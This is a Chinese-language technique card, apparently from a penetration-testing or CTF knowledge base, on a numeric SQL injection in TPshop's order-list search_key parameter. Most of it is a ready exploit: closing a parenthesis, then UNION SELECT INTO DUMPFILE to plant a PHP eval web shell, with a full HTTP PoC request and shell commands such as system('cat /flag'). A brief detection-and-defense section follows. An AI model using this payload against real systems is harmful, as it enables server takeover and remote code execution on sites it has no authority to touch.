---
id: web-generic-sqli-numeric-order-sn-union-into-dumpfile
title: 数字型拼接注入 order_sn 闭合括号后 UNION SELECT 写入 INTO DUMPFILE 落 WebShell
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-numeric-union-into-dumpfile
tags:
- sqli
- mysql
- union-select
- into-dumpfile
- webshell
- php
- tpshop
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V960
  verified_at: '2026-11-18T07:16:57+08:00'
  notes: 已对照原文与图7核对：调试页实际SQL为 SELECT COUNT(*) ... WHERE ( user_id=2661 and order_sn=1 and updatexml(...) ) LIMIT 1，1105 Only constant XPATH queries；search_key=1) 闭合TP5自动加的外层括号后 union select into dumpfile 写 /var/www/html/runtime/.2.php。已修正原文中'COUNT(*)聚合括号'的错误描述。未执行PoC
url: /docs/web/generic/sqli/web-generic-sqli-numeric-order-sn-union-into-dumpfile/
draft: false
kb_aliases:
- TPshop 订单查询注入
- order_sn 数字型注入
- union select into dumpfile
- 注入写马 报错注入失败改 dumpfile
- search_key 注入
---

## 一句话结论

订单列表查询把 `search_key` 直接拼进 `$where .= " and order_sn=$search_key"`，形成数字型注入；当目标 MySQL 对 `updatexml` 报错注入报 1105（Only constant XPATH queries are supported）时，可改用 `1)union select '<?php eval($_REQUEST[1])?>' into dumpfile "<webroot>/runtime/.2.php";%23` 闭合括号后直接写入 WebShell。

## 原理

- 拼接点：`$where = " user_id=$this->user_id "` 后再 `$where .= " and order_sn=$search_key"`，`$search_key` 来自 `I('search_key')` 仅 `trim()`，无类型转换与转义，SQL 形如 `SELECT COUNT(*) ... WHERE user_id=2661 and order_sn=<注入>`，`$search_key` 未被引号包裹，是数字型注入；
- 报错注入受限：`updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)` 在部分 MySQL 版本/客户端返回 `SQLSTATE[HY000] General error: 1105 Only constant XPATH queries are supported`（新版 MySQL 对 updatexml 的常量 XPATH 限制），报错回显通道不可用；
- 改写为写文件：数字型注入无需引号闭合，先用 `1)` 闭合 TP5 按字符串 where 条件自动加上的外层括号（原文调试页可见实际 SQL 为 `SELECT COUNT(*) ... WHERE ( user_id=2661 and order_sn=<注入> ) LIMIT 1`），随后 `union select '<?php ...?>' into dumpfile '<绝对路径>'` 把常量字符串写入服务器文件；`dumpfile` 相比 `outfile` 不做转义、只能写单行，适合写一句话；
- 行尾用 `;%23`（`#` 的 URL 编码）注释掉剩余 SQL，避免语法错误。

## 触发条件

- 存在将用户输入直接拼进数字上下文的 SQL 查询（如订单号/ID 搜索）；
- MySQL 账号具备 `FILE` 权限且 `secure_file_priv` 允许目标路径（Web 目录可写或为相对路径时更易达成）；
- 已知或可枚举 Web 根绝对路径（报错页/phpinfo/日志泄露均可提供）；
- 环境开启 debug 时错误页会回显完整 SQL，有助于快速定位闭合方式。

## 利用步骤

1. 定位注入点：`search_key` 拼进 `order_sn=$search_key`；
2. 先用 `1) and 1=1%23` 与 `1) and 1=2%23` 验证数字型注入与括号闭合；
3. 尝试 `updatexml`/`extractvalue` 报错注入；若返回 1105 XPATH 限制错误则放弃报错通道；
4. 确认 `secure_file_priv` 与可写目录后，用 `into dumpfile` 写一句话到 Web 可解析路径；
5. 访问写入的文件并用 `?1=system('id');` 验证执行。

## PoC

```http
GET /index.php?m=home&c=user&a=return_goods_list&search_key=1)union select '<?php eval($_REQUEST[1])?>' into dumpfile "/var/www/html/runtime/.2.php";%23 HTTP/1.1
Host: target
```

写入后访问 `http://target/runtime/.2.php?1=phpinfo();` 验证；`?1=system('cat /flag');` 获取结果。

## 变体与关联

- 若目标不允许 `dumpfile`/`outfile`（`--secure-file-priv` 非空、FILE 权限缺失），可回退到堆叠注入写日志、慢查询日志写马等日志落盘路径；
- 报错注入受限时优先检查 MySQL 版本与 `updatexml` 常量 XPATH 限制，再选择 union 写文件或布尔/时间盲注；
- 与已有"堆叠注入 INTO OUTFILE 写壳"卡的区别：本链是数字型 + `union select ... into dumpfile`，不需要 PDO 多语句堆叠能力。

## 检测与防御

- 所有 SQL 参数使用预处理/参数化，数字型参数强制 `intval`；
- 数据库账号最小权限，禁止 `FILE`，`secure_file_priv` 指向空目录；
- 生产环境关闭 debug 错误回显；
- 审计：监控 `into dumpfile`/`into outfile` 语句、Web 目录下非上传流程创建的 `.php` 文件与 1105 XPATH 类错误日志。
